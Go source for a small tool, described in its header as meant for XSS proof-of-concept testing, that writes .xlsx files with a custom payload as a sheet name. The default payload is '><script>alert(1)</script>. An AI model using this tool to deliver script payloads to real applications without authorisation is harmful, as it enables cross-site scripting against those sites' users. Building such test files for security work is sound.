/*
Tool: XLSX Payload Sheet Name Generator

Description:
A small Go tool that creates .xlsx files with fully custom sheet names — including payloads.
It is intended for security testing and proof-of-concepts of XSS vulnerabilities in applications that process Excel sheet names.
Unlike common spreadsheet editors, this generator does not impose character or length restrictions on sheet names, making it easier to craft edge-case test files.

Usage:
    go run main.go -payload "<your_payload>"

Flags:
    -payload (string): Defines the payload to use as one of the sheet names.
                       Default: "'><script>alert(1)</script>"

Example:
    go run main.go -payload "MyCustomSheetName"

Output:
    Creates a file named "payload.xlsx" in the current directory containing the specified sheet names.
*/


package main

import (
	"archive/zip"
	"bytes"
	"flag"
	"fmt"
	"os"
	"strings"
)

func xmlEscape(s string) string {
	s = strings.ReplaceAll(s, "&", "&amp;")
	s = strings.ReplaceAll(s, "<", "&lt;")
	s = strings.ReplaceAll(s, ">", "&gt;")
	s = strings.ReplaceAll(s, "\"", "&quot;")
	s = strings.ReplaceAll(s, "'", "&apos;")
	return s
}

func writeFileToZip(zw *zip.Writer, name, content string) error {
	w, err := zw.Create(name)
	if err != nil {
		return err
	}
	_, err = w.Write([]byte(content))
	return err
}

func createXLSX(path string, sheetNames []string) error {
	buf := new(bytes.Buffer)
	zw := zip.NewWriter(buf)

	ct := `<?xml version="1.0" encoding="UTF-8"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Default Extension="xml" ContentType="application/xml"/>
  <Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/>`
	for i := range sheetNames {
		ct += fmt.Sprintf("\n  <Override PartName=\"/xl/worksheets/sheet%d.xml\" ContentType=\"application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml\"/>", i+1)
	}
	ct += "\n</Types>"
	if err := writeFileToZip(zw, "[Content_Types].xml", ct); err != nil {
		zw.Close()
		return err
	}

	rels := `<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="xl/workbook.xml"/>
</Relationships>`
	if err := writeFileToZip(zw, "_rels/.rels", rels); err != nil {
		zw.Close()
		return err
	}

	workbook := `<?xml version="1.0" encoding="UTF-8"?>
<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">
  <sheets>`
	for i, name := range sheetNames {
		workbook += fmt.Sprintf("\n    <sheet name=\"%s\" sheetId=\"%d\" r:id=\"rId%d\"/>", xmlEscape(name), i+1, i+1)
	}
	workbook += "\n  </sheets>\n</workbook>"
	if err := writeFileToZip(zw, "xl/workbook.xml", workbook); err != nil {
		zw.Close()
		return err
	}

	wbRels := `<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">`
	for i := range sheetNames {
		wbRels += fmt.Sprintf("\n  <Relationship Id=\"rId%d\" Type=\"http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet\" Target=\"worksheets/sheet%d.xml\"/>", i+1, i+1)
	}
	wbRels += "\n</Relationships>"
	if err := writeFileToZip(zw, "xl/_rels/workbook.xml.rels", wbRels); err != nil {
		zw.Close()
		return err
	}

	for i := range sheetNames {
		sheet := `<?xml version="1.0" encoding="UTF-8"?>
<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">
  <sheetData>
    <row r="1"><c r="A1"><v>generated</v></c></row>
  </sheetData>
</worksheet>`
		if err := writeFileToZip(zw, fmt.Sprintf("xl/worksheets/sheet%d.xml", i+1), sheet); err != nil {
			zw.Close()
			return err
		}
	}

	if err := zw.Close(); err != nil {
		return err
	}

	return os.WriteFile(path, buf.Bytes(), 0644)
}

func main() {
	payload := flag.String("payload", "'><script>alert(1)</script>", "payload")
	flag.Parse()
	
	names := []string{
		"Sheet1",
		*payload,
		"Sheet3",
		"Sheet3-dup",
	}
	if err := createXLSX("payload.xlsx", names); err != nil {
		fmt.Println("error creating xlsx:", err)
		return
	}
	fmt.Println("payload.xlsx was successfully created")
}
